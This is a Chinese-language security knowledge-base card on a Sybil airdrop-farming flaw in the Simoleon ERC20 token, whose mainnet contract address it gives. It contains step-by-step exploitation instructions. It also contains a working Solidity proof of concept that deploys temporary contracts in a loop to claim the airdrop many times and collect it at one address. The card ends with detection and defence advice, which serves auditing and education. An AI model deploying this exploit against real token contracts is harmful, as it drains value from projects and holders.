---
id: blockchain-solidity-transfer-initialize-auto-airdrop-new-contract-sybil-farm
title: ERC20 transfer 内嵌首次交互空投 initialize：批量 new 临时合约地址各领一份空投并即时转账归集
type: scenario
domain: blockchain
path: blockchain/solidity
technique: transfer-embedded-auto-airdrop-new-contract-sybil-farm
tags:
- blockchain
- solidity
- evm
- erc20
- airdrop
- sybil
- new-contract
- business-logic
- mainnet
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1377
  verified_at: '2026-12-18T20:01:29+08:00'
  notes: 已对照原文核对（原文 13 处 jianshu 外链图片本地未下载，无本地图）：Simoleon 合约代码（initialize/transfer/transferFrom/getBalance、_cutoff=_airdropAmount*10000）、攻击合约 call(keccak256(transfer(address,uint256)), collector, 1000000)+selfdestruct、bulid 循环 new、i<=5 得 7,000,000、25/50 成功 80 超 gas 失败、真实攻击者余额 7,110,000 SIM、合约地址 0x86c8bf...571 均与原文一致。文中仅一句外链提及另一 CTF 合约题，无细节，skipped 合理。dedup 复查：与 address-once-limit-new-subcontract 卡同属 new 子合约归集但 sink/触发不同（前者 status 每地址一次+阈值+随机数，本卡 transfer 内嵌 initialize 首次交互自动空投），与其余 related 卡机制不同，无重复。domain==path 首段（blockchain）；原文未标受影响版本（^0.4.8 为编译器版本），无 CVE；未执行 PoC。
url: /docs/blockchain/solidity/blockchain-solidity-transfer-initialize-auto-airdrop-new-contract-sybil-farm/
draft: false
kb_aliases:
- 首次交互自动空投薅羊毛
- initialize 空投批量领取
- 新合约地址领空投
- 空投地址女巫刷量
- Simoleon 空投漏洞
---

## 一句话结论

代币合约把"首次出现的新地址自动领空投"写在 `initialize(address)` 里，并在 `transfer`/`transferFrom` 内部对 `msg.sender` 与收款方 `_to` 都调用它：任何从未出现过的地址（包括攻击者循环 `new` 出来的临时合约地址）只要被转账触及一次就白得一份空投且可立刻转走归集，攻击者批量部署临时合约把空投全部归集到同一地址，只需受区块 gas 上限约束分多笔交易执行。

## 原理

- 合约（Solidity ^0.4.8 的 ERC20 代币）用 `mapping(address => bool) initialized` 记录地址是否"出现过"，空投逻辑如下：

```solidity
uint256 _airdropAmount = 1000000;
uint256 _cutoff = _airdropAmount * 10000;   // 全局总量上限 1e10

function initialize(address _address) internal returns (bool success) {
    if (_totalSupply < _cutoff && !initialized[_address]) {
        initialized[_address] = true;
        balances[_address] = _airdropAmount;
        _totalSupply += _airdropAmount;
    }
    return true;
}
```

- `transfer` 的入口先执行 `initialize(msg.sender)`，余额检查通过后再执行 `initialize(_to)`；`transferFrom` 同理先 `initialize(_from)` 再 `initialize(_to)`。也就是说"领空投"不是一个显式的 claim 入口，而是任何一次转账的副作用。
- 转账检查 `balances[msg.sender] >= _amount && _amount > 0`：调用者刚被 `initialize` 记入 `_airdropAmount` 的余额，金额正好取 `_airdropAmount` 即可通过，把刚到账的空投全额转给收集地址。
- 资格判定只绑定地址：`initialized[address]` 对每个地址只记录一次，EVM 上 `new TempContract()`（CREATE）在同一交易里可以无限产生全新地址，每个新地址都是 `initialized == false` 的"新用户"。因此按地址的去重只能约束单个地址，约束不了"地址数量"这条面。
- 攻击路径：部署一个 `Farmer` 合约循环 `new TempClaim()`；`TempClaim` 在构造函数中调用 `target.transfer(collector, 1000000)`——先被 `initialize(msg.sender)` 记入 1,000,000 空投，再把这 1,000,000 转给 collector。第一次调用还会经 `initialize(_to)` 给 collector 自己记入一份空投。最终收集地址余额 = 1,000,000 × 新合约数 + 收集地址自身首交互空投。
- 保护边界与限制：唯一的全局约束是 `_totalSupply < _cutoff`（总量上限 1e10，即最多 10,000 份空投），它限制损失规模但不阻止薅取。单笔交易的循环次数受区块 gas 上限约束：原文实测循环 ≤50 可成功、80 会因超出 gas 上限失败（交易回滚），因此攻击者按每次 50 个左右分批发交易即可；文章复现中循环 6 次（i<=5）得 7,000,000（含收集地址自身 1,000,000 空投），链上真实攻击者以此方式把余额刷到 7,110,000 SIM。

## 触发条件

- 合约在 `transfer`/`transferFrom` 等常规入口内部自动对"未出现过的地址"发放奖励（`mapping(address => bool) initialized` + 首次即赠），且发放条件只按地址区分。
- 空投代币立即可自由转账/归集（无锁定期、无单笔限制、无白名单）。
- 奖励是真实可交易资产或能当购买力用（本卡为真实 ERC20 代币，攻击者可直接套现/做大额持仓）。
- 攻击者能批量生成新地址：合约 `new` 子合约循环（一次交易内可生成任意多个，受 gas 约束）或大量 EOA。
- 若有全局总量上限，仅降低单次攻击可薅总量，不阻止薅取本身。

## 利用步骤

1. 读源码确认三件事：`initialize(address)` 只校验 `!initialized[addr]` 与 `_totalSupply < _cutoff` 就把 `balances[addr]` 置为 `_airdropAmount`；`transfer`/`transferFrom` 对 `msg.sender`/`_to`（或 `_from`/`_to`）双端调用它；`balances[msg.sender] >= _amount` 的转账门槛可被刚发放的空投余额满足。
2. 部署收集地址（EOA 或合约）。注意收集地址首次被 `initialize(_to)` 触及也会白得一份空投。
3. 写临时合约 `TempClaim`：构造函数里对目标合约调用 `transfer(collector, _airdropAmount)`（即 1,000,000）。执行顺序是 `initialize(msg.sender)` 给自己记 1,000,000 → 余额检查通过 → `initialize(collector)` → 转给 collector。
4. 写 `Farmer` 合约：`deploy(n)` 中 `for (i = 0; i < n; i++) new TempClaim();`。单笔循环次数控制在区块 gas 上限内（原文实测 50 可、80 超限），超了就拆成多笔交易分批调用。也可用 `selfdestruct` 回收临时合约。
5. 重复分批直至收集地址余额达到目标（受 `_totalSupply < _cutoff` 的全局上限约束）。

## PoC

```solidity
pragma solidity ^0.4.8;

interface IToken {
    function transfer(address _to, uint256 _amount) returns (bool);
}

contract TempClaim {
    address constant TARGET = TARGET_ADDR;          // 被薅代币合约地址
    address constant COLLECTOR = COLLECTOR_ADDR;   // 收集地址

    function TempClaim() {
        // 触发目标 transfer：内部 initialize(msg.sender) 给本合约记 1,000,000 空投，
        // initialize(_to) 首次会给 COLLECTOR 也记一份，然后把 1,000,000 转给 COLLECTOR
        require(IToken(TARGET).transfer(COLLECTOR, 1000000));
        selfdestruct(this);
    }
}

contract Farmer {
    function deploy(uint256 n) public {
        for (uint256 i = 0; i < n; i++) {
            new TempClaim();   // 每个新合约地址 initialized=false，各薅一份 1,000,000
        }
    }
}
```

原文复现（Remix + Solidity 0.4.8）：循环 6 次后收集地址余额 7,000,000（6 份转账空投 + 收集地址自身首份空投）；循环 25、50 均可成功，80 因超出区块 gas 上限交易失败，需拆批。

## 变体与关联

- 变体（transferFrom 路径）：`transferFrom` 同样调用 `initialize(_from)`/`initialize(_to)`，攻击者可让一对全新地址走 `approve` + `transferFrom` 领空投再归集；新地址同样用 `new` 构造。
- 变体（EOA 批量）：不写合约，用脚本批量生成 EOA，每个地址调一次 transfer 归集，效果相同（成本更高，且受自身 gas 限制）。
- 变体（近似缺陷）：`getBalance()` 对未初始化地址返回 `balances + _airdropAmount`，任何按 `balanceOf` 做账的逻辑都会把尚未初始化的地址误认为已有空投余额。
- 关联：[[blockchain-solidity-address-once-limit-new-subcontract-sybil-farm]]（CTF 合约的 `status[msg.sender]` 每地址一次 + 最终阈值 `balance[msg.sender] >= 1000000`，同样靠循环 `new` 子合约归集，但需 blockhash 随机数预测必赢；本卡是真实 ERC20 代币的 `initialized` 首次交互自动空投，无猜数、无阈值）。
- 关联：[[blockchain-solidity-airdrop-balance-zero-repeat-claim]]（余额为 0 反复领取：单地址循环清零重领；本卡是批量新地址各领一份）。
- 真实案例：Simoleon（SIM）ERC20 代币主网合约 `0x86c8bf8532aa2601151c9dbbf4e4c4804e042571`，攻击者批量部署临时合约归集，余额达 7,110,000 SIM。

## 检测与防御

- 防御：不要把空投资格绑定在"地址是否首次出现"上并内嵌进转账——空投资格应按快照（历史区块余额、Merkle 白名单）或身份（KYC/信用）发放，每地址与全局双层限额，并加领取时间窗。
- 奖励不可直接转让（锁定期、不可转移积分）或领取与转账解耦并写独立 `claimed` 状态；`initialize(_to)` 这类"转账顺带赠予收款方"的逻辑必须删除。
- 审计信号：`transfer`/`transferFrom` 内部出现 `if (!initialized[addr]) { balances[addr] = ...; totalSupply += ... }`，且 `initialized` 只按地址去重；`getBalance` 对未初始化地址虚拟返回空投量。
- 监控：同一部署者短时间大量 CREATE 新合约、每个新合约只对同一代币合约做一次 `transfer` 到同一收集地址；收集地址余额以 1,000,000 为步长阶梯上升。
